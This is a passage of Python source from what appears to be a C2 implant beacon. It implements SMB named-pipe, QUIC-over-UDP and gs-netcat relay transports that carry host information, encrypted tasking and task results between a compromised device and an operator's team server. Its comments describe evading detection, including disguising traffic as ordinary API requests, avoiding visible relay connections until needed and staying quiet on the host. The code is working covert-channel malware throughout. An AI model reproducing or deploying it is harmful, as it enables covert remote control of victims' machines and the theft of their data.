            sock.sendall(self._smb_netbios_wrap(tree))
            resp = self._smb_recv(sock)
            if not resp:
                sock.close()
                return None
            self._smb_tree_id = resp[40:44]

            # SMB2 Create (open named pipe)
            create = self._smb2_create_pipe(self.smb_pipe_name)
            sock.sendall(self._smb_netbios_wrap(create))
            resp = self._smb_recv(sock)
            if not resp or len(resp) < 84:
                sock.close()
                return None
            self._smb_file_id = resp[132:148]

            return sock
        except Exception as e:
            logger.debug("SMB connect failed: %s", e)
            return None

    def _smb_netbios_wrap(self, data: bytes) -> bytes:
        return b"\x00" + struct.pack(">I", len(data))[1:] + data

    def _smb_recv(self, sock: socket.socket) -> Optional[bytes]:
        try:
            hdr = b""
            while len(hdr) < 4:
                chunk = sock.recv(4 - len(hdr))
                if not chunk:
                    return None
                hdr += chunk
            length = struct.unpack(">I", b"\x00" + hdr[1:4])[0]
            data = b""
            while len(data) < length:
                chunk = sock.recv(min(length - len(data), 65536))
                if not chunk:
                    return None
                data += chunk
            return data
        except Exception:
            return None

    def _smb2_negotiate_request(self) -> bytes:
        # The `_request` suffix is not decoration. This method and
        # `_smb2_tree_connect_request` below used to be called
        # `_smb2_negotiate` and `_smb2_tree_connect`, which are also the
        # names of the smbloot helpers further down this class -- and those
        # come later, so they won. `_smb_connect` called them with the
        # wrong arguments, raised TypeError on its first real statement,
        # caught it, logged at debug level and returned None: the SMB C2
        # transport could never connect, and said nothing about it. A test
        # now walks the project for any name bound twice in one scope.
        hdr = b"\xfeSMB"
        hdr += struct.pack("<H", 64)         # StructureSize
        hdr += struct.pack("<H", 0)          # CreditCharge
        hdr += struct.pack("<I", 0)          # Status
        hdr += struct.pack("<H", 0)          # Command: NEGOTIATE
        hdr += struct.pack("<H", 1)          # CreditRequest
        hdr += struct.pack("<I", 0)          # Flags
        hdr += struct.pack("<I", 0)          # NextCommand
        hdr += struct.pack("<Q", 1)          # MessageId
        hdr += struct.pack("<I", 0)          # Reserved
        hdr += struct.pack("<I", 0)          # TreeId
        hdr += struct.pack("<Q", 0)          # SessionId
        hdr += b"\x00" * 16                  # Signature
        # Negotiate body
        body = struct.pack("<H", 36)         # StructureSize
        body += struct.pack("<H", 2)         # DialectCount
        body += struct.pack("<H", 1)         # SecurityMode
        body += struct.pack("<H", 0)         # Reserved
        body += struct.pack("<I", 0)         # Capabilities
        body += b"\x00" * 16                 # ClientGuid
        body += struct.pack("<I", 0)         # NegotiateContextOffset
        body += struct.pack("<H", 0)         # NegotiateContextCount
        body += struct.pack("<H", 0)         # Reserved2
        body += struct.pack("<H", 0x0202)    # Dialect SMB 2.0.2
        body += struct.pack("<H", 0x0210)    # Dialect SMB 2.1
        return hdr + body

    def _smb2_session_setup(self) -> bytes:
        hdr = self._smb2_header(1, 0)       # Command: SESSION_SETUP
        # NTLMSSP Negotiate (Type 1) — anonymous
        ntlm = b"NTLMSSP\x00"
        ntlm += struct.pack("<I", 1)        # Type 1
        ntlm += struct.pack("<I", 0xe2088297)  # Flags
        ntlm += b"\x00" * 16                # DomainNameFields + WorkstationFields
        body = struct.pack("<H", 25)         # StructureSize
        body += struct.pack("<B", 0)         # Flags
        body += struct.pack("<B", 1)         # SecurityMode
        body += struct.pack("<I", 0)         # Capabilities
        body += struct.pack("<I", 0)         # Channel
        body += struct.pack("<H", 88)        # SecurityBufferOffset
        body += struct.pack("<H", len(ntlm)) # SecurityBufferLength
        body += struct.pack("<Q", 0)         # PreviousSessionId
        body += ntlm
        return hdr + body

    def _smb2_tree_connect_request(self, host: str) -> bytes:
        hdr = self._smb2_header(3, 0)       # Command: TREE_CONNECT
        path = f"\\\\{host}\\IPC$".encode("utf-16-le")
        body = struct.pack("<H", 9)          # StructureSize
        body += struct.pack("<H", 0)         # Reserved
        body += struct.pack("<H", 72)        # PathOffset (from start of header)
        body += struct.pack("<H", len(path)) # PathLength
        body += path
        return hdr + body

    def _smb2_create_pipe(self, pipe_name: str) -> bytes:
        hdr = self._smb2_header(5, 0)       # Command: CREATE
        name = pipe_name.encode("utf-16-le")
        body = struct.pack("<H", 57)         # StructureSize
        body += struct.pack("<B", 0)         # SecurityFlags
        body += struct.pack("<B", 2)         # RequestedOplockLevel
        body += struct.pack("<I", 0)         # ImpersonationLevel
        body += struct.pack("<Q", 0)         # SmbCreateFlags
        body += struct.pack("<Q", 0)         # Reserved
        body += struct.pack("<I", 0x001f01ff)  # DesiredAccess: GENERIC_ALL
        body += struct.pack("<I", 7)         # FileAttributes
        body += struct.pack("<I", 7)         # ShareAccess: READ|WRITE|DELETE
        body += struct.pack("<I", 1)         # CreateDisposition: FILE_OPEN
        body += struct.pack("<I", 0)         # CreateOptions
        body += struct.pack("<H", 120)       # NameOffset
        body += struct.pack("<H", len(name)) # NameLength
        body += struct.pack("<I", 0)         # CreateContextsOffset
        body += struct.pack("<I", 0)         # CreateContextsLength
        body += name
        return hdr + body

    def _smb2_header(self, command: int, tree_id_val: int) -> bytes:
        hdr = b"\xfeSMB"
        hdr += struct.pack("<H", 64)
        hdr += struct.pack("<H", 0)          # CreditCharge
        hdr += struct.pack("<I", 0)          # Status
        hdr += struct.pack("<H", command)
        hdr += struct.pack("<H", 1)          # CreditRequest
        hdr += struct.pack("<I", 0)          # Flags
        hdr += struct.pack("<I", 0)          # NextCommand
        hdr += struct.pack("<Q", 2)          # MessageId
        hdr += struct.pack("<I", 0)          # Reserved
        hdr += getattr(self, "_smb_tree_id", struct.pack("<I", tree_id_val))
        hdr += getattr(self, "_smb_session_id", struct.pack("<Q", 0))
        hdr += b"\x00" * 16                  # Signature
        return hdr

    def _smb_write_pipe(self, sock: socket.socket, data: bytes) -> bool:
        try:
            hdr = self._smb2_header(9, 0)    # Command: WRITE
            body = struct.pack("<H", 49)     # StructureSize
            body += struct.pack("<H", 70)    # DataOffset
            body += struct.pack("<I", len(data))  # Length
            body += struct.pack("<Q", 0)     # Offset
            body += self._smb_file_id        # FileId (16 bytes)
            body += struct.pack("<I", 0)     # Channel
            body += struct.pack("<I", 0)     # RemainingBytes
            body += struct.pack("<H", 0)     # WriteChannelInfoOffset
            body += struct.pack("<H", 0)     # WriteChannelInfoLength
            body += struct.pack("<I", 0)     # Flags
            body += data
            sock.sendall(self._smb_netbios_wrap(hdr + body))
            resp = self._smb_recv(sock)
            return resp is not None
        except Exception:
            return False

    def _smb_read_pipe(self, sock: socket.socket) -> Optional[bytes]:
        try:
            hdr = self._smb2_header(8, 0)    # Command: READ
            body = struct.pack("<H", 49)     # StructureSize
            body += struct.pack("<B", 0)     # Padding
            body += struct.pack("<B", 0)     # Flags
            body += struct.pack("<I", 65536) # Length
            body += struct.pack("<Q", 0)     # Offset
            body += self._smb_file_id        # FileId (16 bytes)
            body += struct.pack("<I", 1)     # MinimumCount
            body += struct.pack("<I", 0)     # Channel
            body += struct.pack("<I", 0)     # RemainingBytes
            body += struct.pack("<H", 0)     # ReadChannelInfoOffset
            body += struct.pack("<H", 0)     # ReadChannelInfoLength
            body += b"\x00"                  # Buffer
            sock.sendall(self._smb_netbios_wrap(hdr + body))
            resp = self._smb_recv(sock)
            if not resp or len(resp) < 84:
                return None
            data_offset = struct.unpack_from("<H", resp, 66)[0] - 64
            data_length = struct.unpack_from("<I", resp, 68)[0]
            return resp[64 + data_offset:64 + data_offset + data_length]
        except Exception:
            return None

    def _beacon_smb(self) -> Optional[dict]:
        """Exchange C2 data over SMB named pipe."""
        sock = self._smb_connect()
        if not sock:
            self._record_leg("smb", _RESCUE_CLASSES["unreachable"])
            return None
        try:
            # No decoy envelope here. _wrap_payload exists to make an HTTP
            # request body look like ordinary API traffic; a named pipe
            # write carries raw bytes with no JSON body for an inspector to
            # read, so the envelope would add length and buy nothing -- and
            # the listener would have to unwrap it again.
            #
            # _system_info() carries both "id" (the implant id, always set)
            # and "agent_id" (None until the server assigns one), so it is
            # the only thing that needs to go in. There used to be an
            # explicit "agent_id": self._agent_id or self._implant_id above
            # the spread, which the spread then overwrote on every call --
            # dead, and misleading about what identifies a beacon on first
            # contact. _beacon_https builds its payload the same way.
            payload = self._encrypt(dict(self._system_info(),
                                         action="beacon" if self._registered
                                         else "register"))
            if not self._smb_write_pipe(sock, payload.encode()):
                self._record_leg("smb", _RESCUE_CLASSES["bad_payload"])
                return None
            resp_data = self._smb_read_pipe(sock)
            if not resp_data:
                # Same hole QUIC had: the pipe was written and answered
                # nothing, which raises no exception, so this leg used to
                # record nothing and packed as `not_attempted`.
                self._record_leg("smb", _RESCUE_CLASSES["timed_out"])
                return None
            try:
                return self._decrypt(resp_data.decode() if isinstance(resp_data, bytes) else resp_data)
            except Exception:
                # This used to fall back to json.loads(resp_data), accepting
                # unencrypted tasking from anything on the pipe. A response
                # that does not decrypt is a failed exchange.
                self._record_leg("smb", _RESCUE_CLASSES["bad_payload"])
                return None
        except Exception as e:
            logger.debug("SMB beacon failed: %s", e)
            # HTTPS and QUIC both recorded from their except branch; SMB
            # recorded only its connect failure, so everything that went
            # wrong after a successful connect was invisible.
            self._record_leg("smb", _rescue_class_of(e))
            return None
        finally:
            try:
                sock.close()
            except Exception:
                pass

    def _send_result_smb(self, task_id: str, status: str, output: str,
                         data: Optional[dict] = None):
        sock = self._smb_connect()
        if not sock:
            return
        try:
            result = {
                "action": "result",
                "agent_id": self._agent_id or self._implant_id,
                "task_id": task_id,
                "status": status,
                "output": output,
            }
            if data:
                result["data"] = data
            # Same reasoning as the check-in above: no envelope on a pipe.
            payload = self._encrypt(result)
            self._smb_write_pipe(sock, payload.encode())
            self._smb_read_pipe(sock)
        except Exception as e:
            logger.debug("SMB result send failed: %s", e)
        finally:
            try:
                sock.close()
            except Exception:
                pass

    # ── QUIC (UDP) transport ──

    def _quic_send(self, data: dict) -> Optional[dict]:
        """Lightweight QUIC-like C2 channel over UDP with TLS-style framing."""
        try:
            host = self.quic_server
            port = 4433
            if ":" in host:
                host, port = host.rsplit(":", 1)
                port = int(port)
            if not host:
                # An enabled leg with no `c2.fallback.quic.server`. Refused
                # by name rather than resolved, because the platforms
                # disagree about what an empty name means:
                # `getaddrinfo("", 4433, AF_INET, SOCK_DGRAM)` answers
                # ('127.0.0.1', 4433) on macOS and raises gaierror on
                # glibc. Measured both ways. Aiming an implant's traffic at
                # loopback because a key was left blank is not a default
                # worth having on either.
                logger.debug("QUIC leg has no server configured")
                self._record_leg("quic", _RESCUE_CLASSES["resolve_failed"])
                return None

            # No envelope on a datagram either: there is no HTTP body to
            # disguise, and the frame header below already describes the
            # length the receiver needs.
            payload = self._encrypt(data).encode()

            # Frame: [4-byte length][payload]
            frame = struct.pack(">I", len(payload)) + payload

            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(10)
            self._way_out_bind_socket(sock)

            # Resolved once, and kept, so an answer can be held to it. The
            # loop below used to read with `recvfrom` and throw the source
            # address away, so anything that could reach this ephemeral port
            # could put a fragment into the reassembly. It cannot inject
            # *tasking* -- that needs the key -- so what it costs is the
            # channel, not control of it; but the listener keys its own
            # reassembly on the sender's address, and a listener cannot
            # compensate for a client that does not. Resolution happens here
            # rather than per datagram because `c2.fallback.quic.server` may
            # name a host, and the source of a legitimate answer is the
            # address this actually sent to, not the name.
            peer = socket.getaddrinfo(host, port, socket.AF_INET,
                                      socket.SOCK_DGRAM)[0][4]

            # Fragment into 1200-byte QUIC-style datagrams
            frag_size = 1200
            total_frags = (len(frame) + frag_size - 1) // frag_size
            stream_id = struct.unpack(">I", os.urandom(4))[0]

            for i in range(total_frags):
                chunk = frame[i * frag_size:(i + 1) * frag_size]
                # Header: [stream_id(4)][frag_index(2)][total_frags(2)][chunk]
                dgram = struct.pack(">IHH", stream_id, i, total_frags) + chunk
                sock.sendto(dgram, peer)

            # Receive reassembled response
            fragments: dict = {}
            expected = None
            while True:
                try:
                    resp_data, src = sock.recvfrom(1500)
                    if src != peer or len(resp_data) < 8:
                        continue
                    r_stream, r_idx, r_total = struct.unpack(">IHH", resp_data[:8])
                    # The listener echoes the request's stream id
                    # (`listeners/quic.py:_send_frame`), so a fragment under
                    # another one is nobody's answer to this exchange.
                    if r_stream != stream_id:
                        continue
                    expected = r_total
                    fragments[r_idx] = resp_data[8:]
                    if len(fragments) == expected:
                        break
                except socket.timeout:
                    break

            sock.close()

            if not fragments or (expected and len(fragments) < expected):
                # Nothing usable came back, and no exception was raised to
                # say so: an unconnected UDP socket does not get the ICMP
                # port-unreachable delivered on Linux, so a dead endpoint
                # is a plain timeout. Found in the VM -- this leg used to
                # record only from the except branch below, so the quiet
                # path left the record empty and it packed as
                # `not_attempted`. The operator was told "QUIC: not tried"
                # about a leg that was tried and timed out.
                self._record_leg("quic", _RESCUE_CLASSES["timed_out"])
                return None

            reassembled = b""
            for i in sorted(fragments.keys()):
                reassembled += fragments[i]

            resp_len = struct.unpack(">I", reassembled[:4])[0]
            resp_payload = reassembled[4:4 + resp_len]

            try:
                return self._decrypt(resp_payload.decode())
            except Exception:
                # This used to fall back to json.loads(resp_payload),
                # accepting unencrypted tasking from any UDP sender that
                # answered. A response that does not decrypt is a failed
                # exchange -- and one worth telling the operator about,
                # because something on that port answered.
                self._record_leg("quic", _RESCUE_CLASSES["bad_payload"])
                return None
        except Exception as e:
            logger.debug("QUIC beacon failed: %s", e)
            self._record_leg("quic", _rescue_class_of(e))
            return None

    def _beacon_quic(self) -> Optional[dict]:
        # Same shape as _beacon_smb and _beacon_https: _system_info()
        # already carries "id" and "agent_id", and an explicit agent_id
        # above the spread was dead code.
        return self._quic_send(dict(self._system_info(),
                                    action="beacon" if self._registered
                                    else "register"))

    def _send_result_quic(self, task_id: str, status: str, output: str,
                          data: Optional[dict] = None):
        result = {
            "action": "result",
            "agent_id": self._agent_id or self._implant_id,
            "task_id": task_id,
            "status": status,
            "output": output,
        }
        if data:
            result["data"] = data
        self._quic_send(result)

    # ── gsocket (a gs-netcat forward) transport ──
    #
    # The fifth leg, and the only one whose precondition is not "the team
    # server is reachable at an address this implant can name". A
    # `gs-netcat` child dials *out* to the Global Socket Relay Network,
    # the team server's carrier does the same, and the two are paired by a
    # shared secret. So the leg survives the case the other four share:
    # the HTTPS URL, the DNS zone, the SMB host and the QUIC host all
    # blocked or burned at once.
    #
    # Four properties are deliberate, and three of them are copies.
    #
    # **The secret never reaches a command line.** `gs-netcat` accepts
    # `-s <secret>` and its own documentation warns against it, because
    # `ps` is world-readable -- and on an implant it is readable by
    # whoever found the device. `-k <path>` only, here and nowhere else.
    #
    # **The leg is lazy with a warm latch.** The carrier does not run at
    # beacon start: a healthy implant holds no GSRN connection at all,
    # because a connection to a third-party relay network is a thing a
    # defender can see and nothing an implant should be holding while
    # HTTPS works. It starts the first time a cycle ends with no upstream
    # leg having delivered -- the same condition the rescue latch uses --
    # and then stays up for the life of the process, so the second outage
    # costs no readiness wait.
    #
    # **The binary is verified before it is exec'd**, by a copy of
    # `gsocket/carrier.binary_problem`. The copy is forced: this file is
    # served to a target as source text and may import nothing from this
    # repository. `test_gsocket_leg` compares the two word for word, as
    # `test_dns_rescue` compares the rescue format's copy, because two
    # checks that disagree about wording are two checks that will
    # disagree about behaviour next.
    #
    # **The HTTP path is the one the HTTPS leg uses**, aimed at the
    # forward instead of at the callback URL. There is no second client:
    # the far end of the forward is the same beacon socket, so the
    # malleable C2 profile applies inside the pipe unchanged, and a
    # failure inside the pipe is recorded against `gsocket` because
    # `_https_post` is told which leg to blame.
    #
    # Which address the child's own `-p` forward *binds* is not known;
    # the question, the one-line check that would settle it and what
    # depends on the answer are recorded above `GsocketCarrier.argv` in
    # `software/c2/gsocket/carrier.py`. Nothing here depends on it: this
    # leg only ever **connects** to `127.0.0.1`.

    def _gsocket_settings(self, block: dict) -> str:
        """Read the leg's settings; return why one is unusable, or "".

        A reason and not an exception, because `Beacon.__init__` is on the
        path of every implant that has a config file at all: a bad
        `local_port` in one leg must cost that leg and not the beacon.

        The minimums are the ones `gsocket/config.validate_leg` uses, for
        the reasons it gives -- a `restart_delay_seconds` of zero restarts
        `gs-netcat` as fast as it can fail, which is a busy loop and a
        flood of joins on the relay network, both loud in exactly the
        place an implant has to be quiet; a `ready_timeout_seconds` of
        zero declares every carrier not-ready the instant it started, so
        the leg would never be used and nothing would say why. This is not
        a second validator: it reads five values for use and refuses one
        it cannot use. Strict validation stays on the team server's
        startup path, which already has it.
        """
        if not self.gsocket_secret_file.strip():
            return ("c2.fallback.gsocket.secret_file is empty, and the "
                    "secret is this leg's whole address on the relay "
                    "network -- `gs-netcat -k <path>` has nothing to read. "
                    "Nothing in this repository writes that file: create it "
                    "by hand on this host, mode 0600, holding the secret "
                    "and nothing else. The GSRN section of "
                    "docs/LISTENERS.md gives the command")

        scheme = block.get("scheme", _GSOCKET_DEFAULTS["scheme"])
        # Normalised rather than compared as written: a URL scheme is
        # case-insensitive, and what it becomes is a URL, which wants one
        # spelling.
        normalised = scheme.strip().lower() if isinstance(scheme, str) else None
        if normalised not in ("http", "https"):
            return ("c2.fallback.gsocket.scheme is %r; it must be http or "
                    "https" % (scheme,))
        self.gsocket_scheme = normalised

        port = block.get("local_port", _GSOCKET_DEFAULTS["local_port"])
        # bool is an int in Python, and `local_port: true` is a plausible
        # YAML typo that would otherwise pass as port 1.
        if isinstance(port, bool) or not isinstance(port, int) \
                or not 1 <= port <= 65535:
            return ("c2.fallback.gsocket.local_port is %r; it must be an "
                    "integer between 1 and 65535, because it is the port "
                    "the forward comes out at and the port this leg then "
                    "addresses on 127.0.0.1" % (port,))
        self.gsocket_local_port = port

        for key, minimum, attribute in (
                ("restart_delay_seconds", 1, "gsocket_restart_delay_seconds"),
                ("max_restarts", 0, "gsocket_max_restarts"),
                ("ready_timeout_seconds", 1, "gsocket_ready_timeout_seconds")):
            value = block.get(key, _GSOCKET_DEFAULTS[key])
            if isinstance(value, bool) or not isinstance(value, int) \
                    or value < minimum:
                return ("c2.fallback.gsocket.%s is %r; it must be an integer "
                        "of at least %d" % (key, value, minimum))
            setattr(self, attribute, value)
        return ""

    def _gsocket_base(self) -> str:
        """Where this leg posts: the near end of its own forward.

        `127.0.0.1` because that is the address this process *connects*
        to, which is settled whatever the child turns out to bind.
        """
        return "%s://127.0.0.1:%d/api/v1" % (self.gsocket_scheme,
                                             self.gsocket_local_port)

    def _gsocket_argv(self) -> List[str]:
        """`gs-netcat -k <secret_file> -w -p <local_port>`.

        A copy of `gsocket/carrier.implant_argv`, which exists in that
        file next to the server's shape so that a reviewer has something
        to compare this against; `test_gsocket_leg` compares them.

        `-w` makes this end a client that **waits** for its peer rather
        than one that fails when the peer is not there yet, and the normal
        case is exactly that: an implant powers up in a cupboard long
        before anybody starts the team server.
        """
        return [os.fspath(self.gsocket_binary_path),
                "-k", os.fspath(self.gsocket_secret_file),
                "-w",
                "-p", str(self.gsocket_local_port)]

    def _gsocket_environment(self) -> Dict[str, str]:
        """This process's environment, less anything of ours.

        A copy of `gsocket/carrier._child_environment`, and a deny rule
        rather than an allow list for the reason given there: `gs-netcat`
        reads `HOME`, the proxy variables and the relay overrides, and a
        variable withheld from it produces a carrier that joins the relay
        network and never finds its peer -- the one failure here that
        looks identical to a hostile network, a wrong secret and a peer
        that is simply off.

        What is dropped is every `RACCOON_*` variable, which is where this
        project keeps its own secrets, and `GSOCKET_ARGS`, which gsocket's
        tools append to the argv built above.
        """
        return {
            name: value
            for name, value in os.environ.items()
            if not name.startswith(_GSOCKET_ENVIRONMENT_PREFIX_DENIED)
            and name not in _GSOCKET_ENVIRONMENT_DENIED
        }

    def _gsocket_binary_problem(self) -> Optional[str]:
        """Why this leg's `gs-netcat` cannot be exec'd, or `None`.

        A deliberate copy of `gsocket/carrier.binary_problem`, reason
        strings included, because this file may import nothing from this
        repository. Existence, the executable bit and the SHA-256, in that
        order, each returning a reason rather than raising -- the caller
        decides whether a reason is fatal, and here it is: a leg with no
        binary is a leg that is off, recorded as `binary_missing`.

        One clause of the digest-mismatch reason reads oddly from an
        implant's side: it speaks of "the secret that fronts the beacon
        socket", which is the team server's framing. It is copied
        unchanged on purpose. The wording is a known, parked review
        finding, and a divergence improvised here would break the test
        that compares the two checks and hide the parked item with it.

        `sha256` empty skips the digest check, exactly as
        `c2.sliver.sha256` does: a deployment that never measured its
        binary still has to be able to run one.
        """
        path = os.fspath(self.gsocket_binary_path)
        if not path.strip():
            # An empty `binary_path`, which is what a configuration
            # written before anybody installed gs-netcat holds. Said
            # plainly, because `os.stat("")` would otherwise produce a
            # reason whose subject is an empty string -- a sentence
            # beginning ": no such file", which reads as a bug in this
            # check rather than as a missing setting.
            return ("no gs-netcat binary is configured: binary_path is empty, "
                    "so there is nothing for the carrier to exec")
        try:
            status = os.stat(path)
        except FileNotFoundError:
            return ("%s: no such file, so there is no gs-netcat to exec. "
                    "Install the binary at that path, or correct the "
                    "configured binary_path" % path)
        except OSError as exc:
            return ("%s: cannot be examined: %s. Until that is answered the "
                    "carrier cannot know what it would be exec'ing"
                    % (path, exc))

        if not stat.S_ISREG(status.st_mode):
            # A directory carries the executable bit, so an exec-bit check
            # on its own passes one and the failure arrives from the spawn
            # as a bare permission error against a path that looks right.
            return ("%s: not a regular file, so it is not a binary this "
                    "carrier can exec" % path)

        if not os.access(path, os.X_OK):
            return ("%s: mode is 0o%03o, and the user running this process "
                    "may not execute it. The carrier execs gs-netcat "
                    "directly, so either chmod +x that file or point "
                    "binary_path at a copy this user may run"
                    % (path, stat.S_IMODE(status.st_mode)))

        expected = (self.gsocket_sha256 or "").strip().lower()
        if not expected:
            # Empty is "do not verify", the meaning c2.sliver.sha256 has.
            return None

        digest = hashlib.sha256()
        try:
            with open(path, "rb") as handle:
                while True:
                    chunk = handle.read(_GSOCKET_HASH_CHUNK)
                    if not chunk:
                        break
                    digest.update(chunk)
        except OSError as exc:
            return ("%s: cannot be read to check its sha256: %s. An "
                    "unverifiable binary is treated as a failed check and "
                    "not as a passed one" % (path, exc))

        actual = digest.hexdigest()
        if actual != expected:
            return ("%s: its sha256 is %s, but the configuration expects %s. "
                    "Either the digest in the configuration is stale, or "
                    "this is not the binary that was measured -- and the "
                    "second one is a gs-netcat somebody else put there, "
                    "which would be handed the secret that fronts the beacon "
                    "socket" % (path, actual, expected))
        return None

    def _gsocket_start(self) -> bool:
        """Bring the carrier up if it is not, and say whether it is now.

        **The one place that spawns the child, reached from two callers.**
        `_beacon_loop` calls it where it concludes that no upstream leg
        delivered: that is the latch, from either of the two positions the
        egress decider gives it, and it is also the whole restart loop,
        since a cycle whose carrier died is a cycle where nothing
        delivered and the same condition brings it back. `_egress_gsocket`
        calls it for `egress gsocket`, which is an operator asking for
        that same start now instead of at the end of the next failed
        cycle -- and also how a `gsocket` rule of the decider's policy
        reaches the carrier. Both arrive here, so there is still exactly
        one place in this process that execs a `gs-netcat`, one restart
        delay and one attempt ceiling.

        The invariant is about the restart loop and not about the number
        of callers, which is why a second caller costs nothing where a
        timer or a watcher thread would cost something: either of those
        would be a *second* restart loop, and a restart loop in two places
        is a child that reappears after something stopped it -- which is
        what `carrier.py` and `supervisor.py` each say about themselves.
        So there is deliberately no timer and no watcher thread, and
        anything that wants the carrier up asks here rather than spawning
        one of its own.

        Never raises. Both callers run on the beacon thread, and the
        latch's call sits between a failed cycle and the rescue, where an
        exception would cost the rescue that is about to carry the reason.
        With the egress decider enabled the latch moves to just after the
        rescue instead, where an exception would cost the beacon its loop;
        the rule is the same from either position.
        """
        if not self.gsocket_enabled:
            return False
        if self._gsocket_problem:
            # Latched: the binary is not there, or the restart ceiling is
            # reached. Recorded on every cycle all the same -- the leg was
            # reached and produced nothing, and a record left empty packs
            # as `not_attempted`, which told an operator "QUIC: not tried"
            # about a leg that had timed out until that was fixed.
            self._record_leg("gsocket", self._gsocket_problem_class)
            return False

        proc = self._gsocket_proc
        if proc is not None:
            if proc.poll() is None:
                return True
            # It died on its own. `poll` has just reaped it; the exit code
            # is the only thing distinguishing "the relay refused us" from
            # "somebody killed it", and the child's output goes to
            # DEVNULL, as the tunnel child's does, so there is nothing
            # else to say.
            logger.debug("gsocket: the carrier (pid %d) is gone, exit %s",
                         proc.pid, proc.poll())
            self._gsocket_proc = None
            self._gsocket_ready_seen = False
            self._record_leg("gsocket", _RESCUE_CLASSES["carrier_failed"])
            if self.gsocket_max_restarts and \
                    self._gsocket_starts > self.gsocket_max_restarts:
                self._gsocket_problem = (
                    "the carrier has been started %d times and "
                    "max_restarts is %d, so this leg will not start another"
                    % (self._gsocket_starts, self.gsocket_max_restarts))
                self._gsocket_problem_class = \
                    _RESCUE_CLASSES["carrier_failed"]
                logger.warning("The gsocket leg is off: %s",
                               self._gsocket_problem)
                return False
            waited = time.monotonic() - (self._gsocket_started_at or 0.0)
            if waited < self.gsocket_restart_delay_seconds:
                # Measured from the previous start and not from the death,
                # so a carrier that ran for a week comes back on the next
                # cycle while one that failed on exec waits. The delay is
                # what keeps a `gs-netcat` that cannot work from being a
                # busy loop on the implant and a flood of joins on the
                # relay network.
                logger.debug("gsocket: %0.0fs since the last start, delay is "
                             "%ds; not restarting yet",
                             waited, self.gsocket_restart_delay_seconds)
                return False

        problem = self._gsocket_binary_problem()
        if problem is not None:
            # Verified before the exec and not after: a hash check
            # performed after the spawn is a hash check of something
            # already running. Latched, so the digest of a multi-megabyte
            # file is taken once rather than on every cycle, and so the
            # reason is logged once.
            self._gsocket_problem = problem
            self._gsocket_problem_class = _RESCUE_CLASSES["binary_missing"]
            logger.warning("The gsocket leg is off: %s", problem)
            self._record_leg("gsocket", _RESCUE_CLASSES["binary_missing"])
            return False

        try:
            self._gsocket_proc = subprocess.Popen(
                self._gsocket_argv(),
                stdin=subprocess.DEVNULL,
                # `gs-netcat` is a pipe tool: anything it wrote to our
                # stdout would land in the beacon's own log stream.
                # Discarded rather than captured, because a captured
                # stream nobody drains fills its pipe buffer and blocks
                # the child.
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                env=self._gsocket_environment(),
                close_fds=True,
                # Its own session, so a signal typed at whatever started
                # this beacon does not reach the carrier before the beacon
                # can take it down in order, and so `_gsocket_stop` can
                # signal the whole group: a `gs-netcat` that spawned
                # anything would otherwise leave it behind holding this
                # implant's address on the relay network.
                start_new_session=True)
        except OSError as exc:
            # Not latched: a host out of processes or descriptors is a
            # state that passes, unlike a binary that is not there.
            self._gsocket_proc = None
            logger.debug("gsocket: could not exec %s: %s",
                         self.gsocket_binary_path, exc)
            self._record_leg("gsocket", _RESCUE_CLASSES["carrier_failed"])
            return False

        self._gsocket_starts += 1
        self._gsocket_started_at = time.monotonic()
        self._gsocket_ready_seen = False
        logger.debug("gsocket: carrier started as pid %d, forward on "
                     "127.0.0.1:%d", self._gsocket_proc.pid,
                     self.gsocket_local_port)
        return True

    def _gsocket_forward_accepts(self) -> bool:
        """Whether something accepts on the forward's port, right now."""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(_GSOCKET_PROBE_TIMEOUT)
        try:
            sock.connect(("127.0.0.1", self.gsocket_local_port))
            return True
        except OSError:
            return False
        finally:
            try:
                sock.close()
            except OSError:
                pass

    def _gsocket_ready(self) -> bool:
        """Whether the carrier is up and its forward can be posted to.

        Two things, in this order, and the order is what makes the answer
        usable. The child first: a forward port that accepts while our
        child is gone is somebody else's socket, and posting a check-in
        into it would send this implant's envelope to whatever bound the
        port. Then the forward itself.

        `ready_timeout_seconds` bounds the wait, and the wait is rarer than
        the setting's name suggests: the window is measured from the
        carrier's start, so once it has closed this returns at once, and
        once the forward has answered once it is not probed again. The
        latch starts the carrier at the *end* of a failed cycle, a whole
        beacon interval before the next one, so on the ordinary tasking
        path the window has always closed and this costs one connect
        attempt. The one place it really blocks is the fifth-failure
        re-registration, which starts the carrier and then walks
        `_registration_legs()` in the same pass. That is the warm
        half of the latch -- the second outage pays nothing, because the
        request about to go through the forward is a better probe than a
        connect that is thrown away, and a connect-and-close on every
        cycle would cost a relay session and a stray connection to the
        team server's beacon socket for an answer the request is about to
        give.
        """
        proc = self._gsocket_proc
        if proc is None or proc.poll() is not None:
            return False
        if self._gsocket_ready_seen:
            return True

        deadline = (self._gsocket_started_at or time.monotonic()) \
            + self.gsocket_ready_timeout_seconds
        while True:
            if proc.poll() is not None:
                # The commonest way this leg fails on a real host: the
                # forward's port is already taken, so `gs-netcat` exits
                # at once. Answered here rather than waited out, because
                # the window would otherwise be spent on a child that is
                # already gone.
                logger.debug("gsocket: the carrier exited with %s before its "
                             "forward came up", proc.poll())
                return False
            if self._gsocket_forward_accepts():
                self._gsocket_ready_seen = True
                return True
            if time.monotonic() >= deadline:
                logger.debug("gsocket: the forward on 127.0.0.1:%d did not "
                             "come up within %ds", self.gsocket_local_port,
                             self.gsocket_ready_timeout_seconds)
                return False
            if not self._running:
                # A stop arrived while we were waiting. `Beacon.stop`
                # joins this thread for five seconds and a readiness
                # window can be twenty, so a wait that ignored this would
                # outlive the join and post a check-in through a forward
                # the stop was about to take down.
                return False
            time.sleep(_GSOCKET_READY_POLL)

    def _gsocket_stop(self) -> None:
        """Take the carrier down. Called when the beacon stops, and there only.

        Not part of the latch: the latch starts the carrier and never
        stops it, which is what makes the second outage free. This exists
        because a `gs-netcat` that outlived the beacon would hold this
        implant's address on the relay network with nothing behind it, and
        the team server's carrier would keep pairing with it -- the same
        reason `Beacon.stop` takes the tunnel child with it.

        Safe when nothing is running, and deliberately so: `Beacon.stop`
        calls it without first working out whether a carrier was ever
        started.
        """
        proc = self._gsocket_proc
        self._gsocket_proc = None
        self._gsocket_ready_seen = False
        if proc is None or proc.poll() is not None:
            return
        logger.info("Beacon stopping: taking gsocket carrier pid %d with it",
                    proc.pid)
        self._gsocket_signal(proc, hard=False)
        code, _ = self._child_ending(proc)
        if code is None:
